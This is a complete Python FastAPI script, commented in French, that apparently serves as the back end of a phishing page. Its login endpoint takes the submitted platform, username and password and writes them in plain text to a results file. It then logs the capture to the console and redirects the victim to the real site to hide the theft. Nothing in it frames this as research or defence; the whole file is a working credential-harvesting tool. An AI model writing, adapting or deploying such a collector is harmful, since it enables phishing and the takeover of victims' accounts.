from fastapi import FastAPI, Form, Request
from fastapi.responses import RedirectResponse
import uvicorn

app = FastAPI()

@app.post("/login")
async def login(platform: str = Form(...), user: str = Form(...), pswd: str = Form(...)):
    # Sauvegarde des données dans un fichier
    with open("results.txt", "a") as f:
        f.write(f"PLATFORM: {platform} | USER: {user} | PASS: {pswd}\n")
    
    print(f"\n[!] Données reçues pour {platform} : {user}")
    
    # Redirection vers le vrai site après capture
    return RedirectResponse(url=f"https://www.{platform}.com", status_code=302)

if __name__ == "__main__":
    uvicorn.run(app, host="127.0.0.1", port=8080)

